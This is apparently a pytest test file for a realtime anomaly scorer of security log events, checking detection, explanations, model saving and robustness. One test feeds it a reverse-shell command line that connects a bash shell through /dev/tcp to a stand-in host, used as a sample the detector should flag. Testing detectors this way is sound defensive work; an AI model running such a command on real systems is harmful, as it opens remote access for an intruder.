import pickle

import numpy as np
import pytest
from conftest import normal_events

from primary.model_health import CANARY_EVENTS, ModelHealth
from primary.realtime_scorer import RealtimeScorer


def test_normal_traffic_stays_quiet():
    scorer = RealtimeScorer()
    scores = [r["anomaly_score"] for r in scorer.score_many(normal_events(1500))[300:]]
    assert np.percentile(scores, 99) < 0.3
    assert max(scores) < 0.65


def test_attacks_stand_out(scorer):
    scores = [scorer.score_event(e, learn=False)["anomaly_score"] for e in CANARY_EVENTS]
    assert np.mean(scores) > 0.5


def test_reverse_shell_by_a_known_admin_is_explained(scorer):
    result = scorer.score_event({
        "event_id": 4672, "timestamp": "2026-12-07T10:00:00Z", "SubjectUserName": "alice", "computer": "web",
        "NewProcessName": "sudo", "CommandLine": "/bin/bash -c bash -i >& /dev/tcp/192.0.2.9/4444",
    }, learn=False)
    assert result["is_anomaly"]
    assert result["reasons"][0]["feature"] == "suspicious words"


def test_a_new_colleague_is_not_an_attack(scorer):
    result = scorer.score_event({
        "event_id": 4624, "timestamp": "2026-12-07T10:00:00Z", "SubjectUserName": "newhire",
        "computer": "ws9", "NewProcessName": "sshd",
    }, learn=False)
    assert result["severity"] == "LOW"


def test_scoring_without_learning_changes_nothing(scorer):
    times = scorer._score_times
    scorer._score_times = None
    before = pickle.dumps(scorer)
    scorer._score_times = times
    for event in CANARY_EVENTS:
        scorer.score_event(event, learn=False)
    scorer._score_times = None
    assert pickle.dumps(scorer) == before


def test_block_and_single_scoring_agree(scorer):
    other = pickle.loads(pickle.dumps(scorer))
    events = normal_events(40, seed=9)
    one_by_one = [scorer.score_event(e, learn=False)["anomaly_score"] for e in events]
    together = [r["anomaly_score"] for r in other.score_many(events, [False] * len(events))]
    assert one_by_one == pytest.approx(together)


def test_nothing_is_judged_before_warmup():
    result = RealtimeScorer().score_event(CANARY_EVENTS[0])
    assert result["warming_up"] and result["anomaly_score"] == 0.0


def test_broken_fields_do_not_crash(scorer):
    for event in ({}, {"event_id": "x", "timestamp": "yesterday"}, {"CommandLine": None, "SubjectUserName": 7}):
        assert 0 <= scorer.score_event(event)["anomaly_score"] <= 1


def test_saved_model_survives_a_restart(scorer, tmp_path):
    path = str(tmp_path / "model.pkl")
    scorer.save(path)
    event = CANARY_EVENTS[0]
    assert RealtimeScorer.load(path).score_event(event, learn=False)["anomaly_score"] == \
        scorer.score_event(event, learn=False)["anomaly_score"]


def test_model_of_another_version_is_refused(scorer, tmp_path):
    scorer.version = 1
    path = str(tmp_path / "model.pkl")
    scorer.save(path)
    with pytest.raises(ValueError):
        RealtimeScorer.load(path)


def test_freeze_survives_a_restart(scorer, tmp_path):
    ModelHealth(scorer, health_dir=str(tmp_path)).freeze("test")
    path = str(tmp_path / "model.pkl")
    scorer.save(path)
    assert ModelHealth(RealtimeScorer.load(path), health_dir=str(tmp_path)).is_frozen
